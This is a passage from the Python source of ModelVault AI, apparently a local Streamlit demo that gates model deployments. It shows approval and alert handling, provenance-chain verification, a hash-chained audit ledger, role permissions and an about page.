        pending = qall("SELECT v.*, m.name FROM versions v JOIN models m ON m.id=v.model_id "
                       "WHERE v.approval='pending' ORDER BY v.created")
        if not pending:
            st.info("No pending requests.")
        for v in pending:
            with st.container(border=True):
                st.markdown(f"**{v['name']} · {v['version']}** " + badge(v["last_status"]),
                            unsafe_allow_html=True)
                st.caption(f"{v['framework']} · {fmt_kb(v['size'])} · anomaly {int(v['anomaly'] or 0)}/100 · "
                           f"sha256 {short(v['sha256'], 16)}")
                can_ap = can("approve")
                verified = v["last_status"] == "VERIFIED"
                b1, b2 = st.columns(2)
                if b1.button("✅ Approve", key=f"ap_{v['id']}",
                             disabled=not (can_ap and verified),
                             help=None if can_ap and verified else
                             ("Requires release engineer / admin" if not can_ap
                              else "Only VERIFIED artifacts may be approved"),
                             use_container_width=True):
                    r = verify_version(v["id"], persist=True, do_audit=False)
                    if r["status"] == "VERIFIED":
                        set_approval(v["id"], "approved", st.session_state.persona_name)
                        audit("approval.approve", v["id"], "production deployment approved")
                        st.toast("✅ Deployment approved")
                        st.rerun()
                    else:
                        st.error(f"Re-verification failed: {r['status']}")
                if b2.button("🚫 Reject", key=f"rj_{v['id']}", disabled=not can_ap,
                             use_container_width=True):
                    set_approval(v["id"], "rejected")
                    audit("approval.reject", v["id"], "deployment rejected")
                    st.toast("🚫 Request rejected")
                    st.rerun()
        blocked = qall("SELECT v.*, m.name FROM versions v JOIN models m ON m.id=v.model_id "
                       "WHERE v.approval='blocked'")
        if blocked:
            with st.expander(f"⛔ Blocked releases ({len(blocked)})"):
                for v in blocked:
                    st.markdown(f"**{v['name']} · {v['version']}** " + badge(v["last_status"])
                                + " — restore integrity in the Attack Lab, then re-request.",
                                unsafe_allow_html=True)
        st.markdown("#### 📒 Deployment ledger")
        ledger = qall("SELECT v.*, m.name FROM versions v JOIN models m ON m.id=v.model_id "
                      "WHERE v.approval='approved' ORDER BY v.approved_at DESC")
        st.dataframe(pd.DataFrame([{
            "Model": v["name"], "Version": v["version"], "Approver": v["approved_by"],
            "Approved at": v["approved_at"], "SHA-256": short(v["sha256"], 16),
        } for v in ledger]), hide_index=True, use_container_width=True)
    with right:
        st.markdown("#### 🚨 Alert feed")
        alerts = qall("SELECT * FROM alerts WHERE state IN ('open','acked') ORDER BY id DESC")
        if not alerts:
            st.success("No active alerts.")
        for a in alerts:
            alert_card(a)
            if a["state"] == "open":
                if st.button(f"👁 Acknowledge #{a['id']}", key=f"ack_{a['id']}",
                             disabled=not can("ack"),
                             help=None if can("ack") else "Requires auditor / engineer / admin"):
                    ex("UPDATE alerts SET state='acked' WHERE id=?", (a["id"],))
                    audit("alert.ack", a["version_id"], f"alert #{a['id']} {a['kind']}")
                    st.toast("👁 Alert acknowledged")
                    st.rerun()
        resolved = qall("SELECT COUNT(*) n FROM alerts WHERE state='resolved'")[0]["n"]
        st.caption(f"✔ {resolved} alerts auto-resolved after successful re-verification.")

# ================================ provenance ================================

def page_provenance():
    st.subheader("🕸️ Provenance Graph — global chain of trust")
    st.caption("Gold diamonds = trusted publishers · red = untrusted · cylinders = datasets · "
               "boxes = artifact versions colored by integrity status.")
    vids = [v["id"] for v in qall("SELECT id FROM versions")]
    st.graphviz_chart(lineage_dot(vids), use_container_width=True)
    st.markdown("#### 🔗 Chain integrity check")
    if st.button("🧪 Verify every parent link"):
        rows = []
        for v in qall("SELECT * FROM versions WHERE parent_id IS NOT NULL"):
            p = q1("SELECT * FROM versions WHERE id=?", (v["parent_id"],))
            man = json.loads(v["manifest"])
            ok = bool(p) and man.get("parent_sha") == p["sha256"] and p["last_status"] not in HARD_FAIL
            rows.append({"Artifact": v["id"], "Parent": v["parent_id"],
                         "Anchor link": "✅ matches" if p and man.get("parent_sha") == p["sha256"] else "❌ broken",
                         "Parent status": p["last_status"] if p else "MISSING",
                         "Verdict": "✅ intact" if ok else "❌ BROKEN"})
        st.table(pd.DataFrame(rows))
        audit("provenance.verify", "registry", f"{sum('✅' in r['Verdict'] for r in rows)}/{len(rows)} links intact")
    st.markdown("#### 🏛️ Publisher trust registry")
    pubs = qall("SELECT * FROM publishers")
    st.dataframe(pd.DataFrame([{
        "Publisher": p["name"], "Type": p["kind"],
        "Trust": "✅ trusted" if p["trusted"] else "🚫 UNTRUSTED",
        "Ed25519 public key": short(p["pub_hex"], 24),
    } for p in pubs]), hide_index=True, use_container_width=True)

# ================================== audit ===================================

def page_audit():
    st.subheader("📜 Tamper-Evident Audit Ledger")
    st.caption("Every entry is hash-chained: entry_hash = SHA-256(prev_hash | ts | actor | role | "
               "action | target | detail). Editing history breaks the chain.")
    ok, bad_id, count, head = audit_chain_check()
    m1, m2 = st.columns(2)
    m1.metric("Ledger entries", count)
    m2.metric("Chain state", "✅ INTACT" if ok else f"❌ BROKEN @ {bad_id}")
    st.caption("Current chain head")
    st.code(head, language=None)
    if st.button("🔐 Re-verify full hash chain", disabled=not can("audit_verify"),
                 help=None if can("audit_verify") else "Requires auditor / admin"):
        ok, bad_id, count, _ = audit_chain_check()
        audit("audit.verify", "ledger", f"entries={count} intact={ok}")
        if ok:
            st.success(f"✅ All {count} entries verified — history is provably untampered.")
        else:
            st.error(f"❌ Chain broken at entry #{bad_id}")
    rows = qall("SELECT id, ts, actor, role, action, target, entry_hash FROM audit "
                "ORDER BY id DESC LIMIT 200")
    df = pd.DataFrame([{**r, "entry_hash": short(r["entry_hash"], 16)} for r in rows])
    st.dataframe(df, hide_index=True, use_container_width=True, height=430)
    if can("export"):
        st.download_button("⬇️ Export full ledger (JSON)",
                           json.dumps(qall("SELECT * FROM audit ORDER BY id"), indent=2),
                           file_name="modelvault_audit_ledger.json", mime="application/json")
    else:
        st.caption("🔒 Export requires auditor / admin role.")

# ================================== about ===================================

def page_about():
    st.subheader("📘 Architecture, Security Model & Demo Script")
    arch = "\n".join([
        "digraph G {", '  bgcolor="transparent"; rankdir=LR;',
        '  node [shape=box style="rounded,filled" fontname="Helvetica" fontsize=11 fillcolor="#2dd4bf" fontcolor="#08131f"];',
        '  edge [color="#4a6f9e"];',
        '  repo [label="Model Repository\\n(SQLite vault)" shape=cylinder fillcolor="#27436b" fontcolor="#dbe8fa"];',
        '  scan [label="Artifact Scanner\\nbytes-only inspection"];',
        '  crypto [label="Cryptographic Verification\\nSHA-256 · Merkle · Ed25519"];',
        '  prov [label="Provenance DB\\ngraph lineage" shape=cylinder fillcolor="#27436b" fontcolor="#dbe8fa"];',
        '  engine [label="Integrity Engine\\nanomaly + policy"];',
        '  dash [label="Approval Dashboard\\nRBAC workflow" fillcolor="#f5c542"];',
        '  repo -> scan -> crypto -> prov -> engine -> dash;',
        '  scan -> engine [label="malware patterns" style=dashed];',
        "}",
    ])
    st.graphviz_chart(arch, use_container_width=True)
    st.markdown("""
**Security guarantees in this demo**
- 🚫 **Never executes artifacts** — no `torch.load`, no ONNX runtime, no TF import. Inspection is pure byte analysis (magic bytes, ZIP directory/CRC reads, entropy, opcode-pattern scan).
- 🧬 **SHA-256 anchor + Merkle chunk tree** — pinpoints *which* 4 KB chunk changed; one flipped byte avalanches ~50% of digest bits.
- 🔐 **Ed25519 signed canonical manifests** — deterministic demo keys (production would use KMS/HSM).
- 🕸️ **Provenance chain** — every fine-tune/export links to its parent's fingerprint; breaks are detected.
- 📜 **Hash-chained audit ledger** — tamper-evident history.
- 🔁 **Reproducible** — synthetic artifacts use deterministic seeds; fingerprints are identical after every reset.
""")
    st.markdown("#### 👥 Role-based permission matrix")
    all_perms = ["register", "sign", "approve", "attack", "restore", "ack", "export", "audit_verify", "reset"]
    st.table(pd.DataFrame([
        {"Role": r, **{p: ("✅" if p in PERMS[r] else "—") for p in all_perms}}
        for r in PERMS]))
    with st.expander("🎥 Demo recording script (for your video)"):
        st.markdown("""
1. **Open the app** — the Live Simulation tab auto-plays: signed artifact → 1-byte flip → hash MISMATCH → quarantine → restore → VERIFIED. Record it.
2. Switch scenarios (corruption, stripped signature, malicious opcodes, valid release) and hit **🔁 Replay**.
3. **Vault Overview** — show KPIs, the seeded TAMPERED incident, anomaly scores.
4. **Artifact Inspector** — show the fingerprint identicon, Ed25519 signature, provenance graph, version compare.
5. **Attack Lab** — flip a byte on an *approved* model → watch approval get **revoked** live.
6. **Approvals & Alerts** — acknowledge the alert, restore the artifact, approve the release.
7. **Audit Ledger** — re-verify the hash chain: provably untampered history.
8. Switch persona to **ML Viewer** — show permission gates locking dangerous actions.
""")
    st.caption("ModelVault AI · synthetic enterprise demo · runs 100% locally · no API keys.")

# =================================== main ===================================

def main():
    st.set_page_config(page_title="ModelVault AI", page_icon="🛡️", layout="wide")
    st.markdown(CSS, unsafe_allow_html=True)
    init_db()
    seed_all()
    with st.sidebar:
        st.markdown("### 🛡️ ModelVault **AI**")
        persona_labels = [p[0] for p in PERSONAS]
        persona = st.selectbox("Signed-in persona", persona_labels, key="persona")
        role = PERSONAS[persona_labels.index(persona)][1]
        st.session_state.persona_name = persona.split(" — ")[0]
        st.session_state.persona_role = role
        st.markdown(f'<span class="mv-badge" style="background:#3fd6dc22;color:#3fd6dc;'
                    f'border:1px solid #3fd6dc66">🔑 {role}</span>', unsafe_allow_html=True)
        st.divider()
        if "nav" not in st.session_state:
            st.session_state.nav = PAGES[0]
        st.radio("Navigation", PAGES, key="nav", label_visibility="collapsed")
        st.divider()
        n_art = q1("SELECT COUNT(*) n FROM versions")["n"]
        n_alert = q1("SELECT COUNT(*) n FROM alerts WHERE state='open'")["n"]
        st.caption(f"📦 {n_art} artifacts · 🚨 {n_alert} open alerts · "
                   f"💾 {os.path.getsize(DB_PATH)/1e6:.1f} MB vault")
        if st.button("🔄 Reset & reseed demo", disabled=not can("reset"),
                     help=None if can("reset") else "Admin only"):
            reset_demo()
        st.caption("100% local · no API keys · artifacts never executed")
    hero()
    page = st.session_state.nav
    if page == PAGES[0]:
        page_simulation()
    elif page == PAGES[1]:
        page_overview()
    elif page == PAGES[2]:
        page_inspector()
    elif page == PAGES[3]:
        page_attack()
    elif page == PAGES[4]:
        page_register()
    elif page == PAGES[5]:
        page_approvals()
    elif page == PAGES[6]:
        page_provenance()
    elif page == PAGES[7]:
        page_audit()
    else:
        page_about()
    st.divider()
    st.caption("ModelVault AI — integrity · provenance · signed releases · deployment gates. "
               "Synthetic demo artifacts; inspection is bytes-only and never executes model code.")

if __name__ == "__main__":
    main()